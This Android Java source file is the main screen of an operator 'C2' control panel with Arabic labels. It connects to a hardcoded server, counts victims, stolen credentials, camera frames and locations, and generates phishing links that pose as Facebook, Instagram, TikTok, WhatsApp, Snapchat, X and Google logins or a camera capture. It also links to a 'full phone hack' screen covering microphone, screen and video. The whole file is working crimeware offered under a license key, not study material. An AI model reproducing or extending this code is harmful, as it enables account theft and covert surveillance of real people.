package com.panel.c2;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.HashMap;
import java.util.Map;

public class MainActivity extends AppCompatActivity {
    private static final String SERVER = "https://seh-2.onrender.com";
    private final Handler ui = new Handler(Looper.getMainLooper());

    private TextView statVictims, statCreds, statFrames, statLocations;
    private final Map<String, TextView> serviceCounters = new HashMap<>();

    private String getLicenseKey() {
        String enc = getSharedPreferences("panel", MODE_PRIVATE).getString("license_key", "");
        if (enc.isEmpty()) return "";
        try {
            return new String(Base64.decode(enc, Base64.DEFAULT), StandardCharsets.UTF_8);
        } catch (Exception e) { return ""; }
    }

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        if (getLicenseKey().isEmpty()) {
            startActivity(new Intent(this, ActivationActivity.class));
            finish();
            return;
        }

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#07070A"));
        scroll.setFillViewport(true);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(44, 56, 44, 80);
        root.setGravity(Gravity.CENTER_HORIZONTAL);

        // Header
        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);
        header.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        LinearLayout titleBox = new LinearLayout(this);
        titleBox.setOrientation(LinearLayout.VERTICAL);
        titleBox.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));

        TextView title = new TextView(this);
        title.setText("Control Panel");
        title.setTextColor(Color.WHITE);
        title.setTextSize(28);
        title.setTypeface(null, Typeface.BOLD);
        titleBox.addView(title);

        TextView subtitle = new TextView(this);
        subtitle.setText("Advanced C2 Dashboard");
        subtitle.setTextColor(Color.parseColor("#6C6C7A"));
        subtitle.setTextSize(12);
        subtitle.setPadding(0, 6, 0, 0);
        titleBox.addView(subtitle);

        header.addView(titleBox);

        GradientDrawable statusBg = new GradientDrawable();
        statusBg.setColor(Color.parseColor("#0E2A1C"));
        statusBg.setCornerRadius(50);
        statusBg.setStroke(2, Color.parseColor("#34C759"));
        TextView status = new TextView(this);
        status.setText("ONLINE");
        status.setTextColor(Color.parseColor("#34C759"));
        status.setTextSize(10);
        status.setTypeface(null, Typeface.BOLD);
        status.setPadding(20, 10, 20, 10);
        status.setBackground(statusBg);
        header.addView(status);

        root.addView(header);
        addSpacer(root, 44);

        root.addView(buildStatsRow());
        addSpacer(root, 48);

        // زر الضحايا
        GradientDrawable victimsBg = new GradientDrawable();
        victimsBg.setColors(new int[]{
                Color.parseColor("#FF3B30"), Color.parseColor("#FF6B8B")});
        victimsBg.setOrientation(GradientDrawable.Orientation.TL_BR);
        victimsBg.setCornerRadius(40);

        LinearLayout victimsCard = new LinearLayout(this);
        victimsCard.setOrientation(LinearLayout.HORIZONTAL);
        victimsCard.setBackground(victimsBg);
        victimsCard.setPadding(40, 44, 40, 44);
        victimsCard.setGravity(Gravity.CENTER_VERTICAL);
        victimsCard.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        victimsCard.setOnClickListener(v -> startActivity(
                new Intent(MainActivity.this, VictimsActivity.class)));

        LinearLayout vText = new LinearLayout(this);
        vText.setOrientation(LinearLayout.VERTICAL);
        vText.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));

        TextView vTitle = new TextView(this);
        vTitle.setText("الضحايا");
        vTitle.setTextColor(Color.WHITE);
        vTitle.setTextSize(22);
        vTitle.setTypeface(null, Typeface.BOLD);
        vText.addView(vTitle);

        TextView vSub = new TextView(this);
        vSub.setText("عرض جميع الضحايا والصور");
        vSub.setTextColor(Color.parseColor("#FFD0D0"));
        vSub.setTextSize(12);
        vSub.setPadding(0, 6, 0, 0);
        vText.addView(vSub);

        victimsCard.addView(vText);

        TextView vArrow = new TextView(this);
        vArrow.setText("›");
        vArrow.setTextColor(Color.WHITE);
        vArrow.setTextSize(40);
        victimsCard.addView(vArrow);

        root.addView(victimsCard);
        addSpacer(root, 24);

        // زر اختراق هاتف كامل
        GradientDrawable fullHackBg = new GradientDrawable();
        fullHackBg.setColors(new int[]{
                Color.parseColor("#6A11CB"), Color.parseColor("#2575FC")});
        fullHackBg.setOrientation(GradientDrawable.Orientation.TL_BR);
        fullHackBg.setCornerRadius(40);

        LinearLayout fullHackCard = new LinearLayout(this);
        fullHackCard.setOrientation(LinearLayout.HORIZONTAL);
        fullHackCard.setBackground(fullHackBg);
        fullHackCard.setPadding(40, 44, 40, 44);
        fullHackCard.setGravity(Gravity.CENTER_VERTICAL);
        fullHackCard.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        fullHackCard.setOnClickListener(v -> startActivity(
                new Intent(MainActivity.this, FullHackActivity.class)));

        LinearLayout fhText = new LinearLayout(this);
        fhText.setOrientation(LinearLayout.VERTICAL);
        fhText.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));

        TextView fhTitle = new TextView(this);
        fhTitle.setText("اخترق هاتف كاملاً");
        fhTitle.setTextColor(Color.WHITE);
        fhTitle.setTextSize(22);
        fhTitle.setTypeface(null, Typeface.BOLD);
        fhText.addView(fhTitle);

        TextView fhSub = new TextView(this);
        fhSub.setText("ميكروفون • شاشة • فيديو • المزيد");
        fhSub.setTextColor(Color.parseColor("#C0D8FF"));
        fhSub.setTextSize(11);
        fhSub.setPadding(0, 6, 0, 0);
        fhText.addView(fhSub);

        fullHackCard.addView(fhText);

        TextView fhArrow = new TextView(this);
        fhArrow.setText("›");
        fhArrow.setTextColor(Color.WHITE);
        fhArrow.setTextSize(40);
        fullHackCard.addView(fhArrow);

        root.addView(fullHackCard);

        // الأدوات
        TextView servicesTitle = new TextView(this);
        servicesTitle.setText("أدوات الاختراق الأساسية");
        servicesTitle.setTextColor(Color.WHITE);
        servicesTitle.setTextSize(18);
        servicesTitle.setTypeface(null, Typeface.BOLD);
        servicesTitle.setPadding(0, 40, 0, 16);
        servicesTitle.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        root.addView(servicesTitle);

        TextView toolsSub = new TextView(this);
        toolsSub.setText("اختر خدمة لتوليد رابط");
        toolsSub.setTextColor(Color.parseColor("#6C6C7A"));
        toolsSub.setTextSize(12);
        toolsSub.setPadding(0, 0, 0, 24);
        toolsSub.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        root.addView(toolsSub);

        root.addView(makeServiceCard("اختراق كاميرا", "Camera Capture", "#FF3B30", "camera"));
        root.addView(makeServiceCard("اختراق فيسبوك", "Facebook Login", "#1877F2", "facebook"));
        root.addView(makeServiceCard("اختراق انستغرام", "Instagram", "#E4405F", "instagram"));
        root.addView(makeServiceCard("اختراق تيك توك", "TikTok", "#25F4EE", "tiktok"));
        root.addView(makeServiceCard("اختراق واتساب", "WhatsApp Web", "#25D366", "whatsapp"));
        root.addView(makeServiceCard("اختراق سناب شات", "Snapchat", "#FFFC00", "snapchat"));
        root.addView(makeServiceCard("اختراق تويتر / X", "X Login", "#FFFFFF", "twitter"));
        root.addView(makeServiceCard("اختراق جوجل", "Google Sign-in", "#4285F4", "google"));

        scroll.addView(root);
        setContentView(scroll);

        loadStats();
    }

    @Override
    protected void onResume() {
        super.onResume();
        loadStats();
    }

    private void addSpacer(LinearLayout parent, int h) {
        View sp = new View(this);
        sp.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, h));
        parent.addView(sp);
    }

    private LinearLayout buildStatsRow() {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        statVictims = makeStatCard(row, "ضحايا", "0", "#FF3B30");
        statCreds = makeStatCard(row, "بيانات", "0", "#FFAA00");
        statFrames = makeStatCard(row, "صور", "0", "#0A84FF");
        statLocations = makeStatCard(row, "مواقع", "0", "#34C759");

        return row;
    }

    private TextView makeStatCard(LinearLayout parent, String label, String value, String colorHex) {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#111116"));
        bg.setCornerRadius(32);
        bg.setStroke(1, Color.parseColor("#1E1E28"));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(20, 28, 20, 28);
        card.setGravity(Gravity.CENTER);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        lp.setMargins(6, 0, 6, 0);
        card.setLayoutParams(lp);

        GradientDrawable dotBg = new GradientDrawable();
        dotBg.setColor(Color.parseColor(colorHex));
        dotBg.setCornerRadius(50);
        View dot = new View(this);
        dot.setBackground(dotBg);
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(40, 6);
        dlp.setMargins(0, 0, 0, 14);
        dot.setLayoutParams(dlp);
        card.addView(dot);

        TextView num = new TextView(this);
        num.setText(value);
        num.setTextColor(Color.WHITE);
        num.setTextSize(26);
        num.setTypeface(null, Typeface.BOLD);
        card.addView(num);

        TextView lbl = new TextView(this);
        lbl.setText(label);
        lbl.setTextColor(Color.parseColor("#6C6C7A"));
        lbl.setTextSize(11);
        lbl.setPadding(0, 6, 0, 0);
        card.addView(lbl);

        parent.addView(card);
        return num;
    }

    private LinearLayout makeServiceCard(String title, String subtitle, String colorHex, String type) {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#111116"));
        bg.setCornerRadius(36);
        bg.setStroke(2, Color.parseColor("#1E1E28"));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(32, 32, 32, 32);

        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.setMargins(0, 0, 0, 20);
        card.setLayoutParams(clp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);

        GradientDrawable dotBg = new GradientDrawable();
        dotBg.setColor(Color.parseColor(colorHex));
        dotBg.setCornerRadius(50);
        View dot = new View(this);
        dot.setBackground(dotBg);
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(14, 14);
        dlp.setMargins(0, 0, 20, 0);
        dot.setLayoutParams(dlp);
        row.addView(dot);

        LinearLayout textBox = new LinearLayout(this);
        textBox.setOrientation(LinearLayout.VERTICAL);
        textBox.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));

        TextView titleView = new TextView(this);
        titleView.setText(title);
        titleView.setTextColor(Color.WHITE);
        titleView.setTextSize(16);
        titleView.setTypeface(null, Typeface.BOLD);
        textBox.addView(titleView);

        TextView subView = new TextView(this);
        subView.setText(subtitle);
        subView.setTextColor(Color.parseColor("#6C6C7A"));
        subView.setTextSize(11);
        subView.setPadding(0, 6, 0, 0);
        textBox.addView(subView);

        row.addView(textBox);

        GradientDrawable cBg = new GradientDrawable();
        cBg.setColor(Color.parseColor("#1A1A24"));
        cBg.setCornerRadius(50);
        TextView counter = new TextView(this);
        counter.setText("0");
        counter.setTextColor(Color.parseColor(colorHex));
        counter.setTextSize(14);
        counter.setTypeface(null, Typeface.BOLD);
        counter.setPadding(22, 12, 22, 12);
        counter.setBackground(cBg);
        row.addView(counter);

        card.addView(row);
        serviceCounters.put(type, counter);

        card.setOnClickListener(v -> generateLink(card, type));
        return card;
    }

    private void generateLink(LinearLayout card, String type) {
        for (int i = card.getChildCount() - 1; i >= 0; i--) {
            if ("linkrow".equals(card.getChildAt(i).getTag())) {
                card.removeViewAt(i);
            }
        }

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setTag("linkrow");
        row.setPadding(0, 24, 0, 0);

        GradientDrawable linkBg = new GradientDrawable();
        linkBg.setColor(Color.parseColor("#0A0A0F"));
        linkBg.setCornerRadius(20);
        linkBg.setStroke(1, Color.parseColor("#1E1E28"));

        TextView linkView = new TextView(this);
        linkView.setText("جاري التوليد...");
        linkView.setTextColor(Color.parseColor("#0A84FF"));
        linkView.setTextSize(13);
        linkView.setPadding(28, 26, 28, 26);
        linkView.setBackground(linkBg);
        linkView.setTextIsSelectable(true);
        LinearLayout.LayoutParams lpLink = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        linkView.setLayoutParams(lpLink);
        row.addView(linkView);

        GradientDrawable copyBg = new GradientDrawable();
        copyBg.setColor(Color.parseColor("#34C759"));
        copyBg.setCornerRadius(20);

        Button copyBtn = new Button(this);
        copyBtn.setText("نسخ");
        copyBtn.setTextColor(Color.WHITE);
        copyBtn.setTextSize(13);
        copyBtn.setTypeface(null, Typeface.BOLD);
        copyBtn.setBackground(copyBg);
        copyBtn.setEnabled(false);
        LinearLayout.LayoutParams lpCopy = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lpCopy.setMargins(12, 0, 0, 0);
        copyBtn.setLayoutParams(lpCopy);
        row.addView(copyBtn);

        card.addView(row);

        final String[] linkHolder = {""};

        copyBtn.setOnClickListener(v -> {
            if (linkHolder[0].isEmpty()) return;
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            cm.setPrimaryClip(ClipData.newPlainText("link", linkHolder[0]));
            Toast.makeText(MainActivity.this, "تم نسخ الرابط", Toast.LENGTH_SHORT).show();
        });

        final String licenseKey = getLicenseKey();

        new Thread(() -> {
            try {
                String url = SERVER + "/newlink?type=" + type;
                if (!licenseKey.isEmpty()) url += "&key=" + licenseKey;

                String resp = httpGet(url);
                JSONObject j = new JSONObject(resp);
                String link = j.getString("url");
                linkHolder[0] = link;

                ui.post(() -> {
                    linkView.setText(link);
                    copyBtn.setEnabled(true);
                });
            } catch (Exception e) {
                ui.post(() -> {
                    linkView.setText("خطأ: تحقق من رابط السيرفر");
                    copyBtn.setEnabled(false);
                });
            }
        }).start();
    }

    private void loadStats() {
        new Thread(() -> {
            try {
                String licenseKey = getLicenseKey();
                String resp = httpGetWithKey(SERVER + "/api/victims", licenseKey);
                JSONArray arr = new JSONArray(resp);
                ui.post(() -> updateStats(arr));
            } catch (Exception e) {}
        }).start();
    }

    private void updateStats(JSONArray arr) {
        int totalVictims = arr.length();
        int totalCreds = 0;
        int totalFrames = 0;
        int totalLocations = 0;

        Map<String, Integer> perType = new HashMap<>();
        perType.put("camera", 0);
        perType.put("facebook", 0);
        perType.put("instagram", 0);
        perType.put("tiktok", 0);
        perType.put("whatsapp", 0);
        perType.put("snapchat", 0);
        perType.put("twitter", 0);
        perType.put("google", 0);

        try {
            for (int i = 0; i < arr.length(); i++) {
                JSONObject v = arr.getJSONObject(i);
                totalCreds += v.optInt("credsCount", 0);
                totalFrames += v.optInt("framesCount", 0);
                if (v.optBoolean("hasLocation", false)) totalLocations++;

                String t = v.optString("type", "camera");
                perType.put(t, perType.getOrDefault(t, 0) + 1);
            }
        } catch (Exception e) { e.printStackTrace(); }

        statVictims.setText(String.valueOf(totalVictims));
        statCreds.setText(String.valueOf(totalCreds));
        statFrames.setText(String.valueOf(totalFrames));
        statLocations.setText(String.valueOf(totalLocations));

        for (Map.Entry<String, TextView> e : serviceCounters.entrySet()) {
            int count = perType.getOrDefault(e.getKey(), 0);
            e.getValue().setText(String.valueOf(count));
        }
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        BufferedReader r = new BufferedReader(
                new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }

    private String httpGetWithKey(String urlStr, String key) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        if (!key.isEmpty()) c.setRequestProperty("x-license-key", key);
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        BufferedReader r = new BufferedReader(
                new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }
}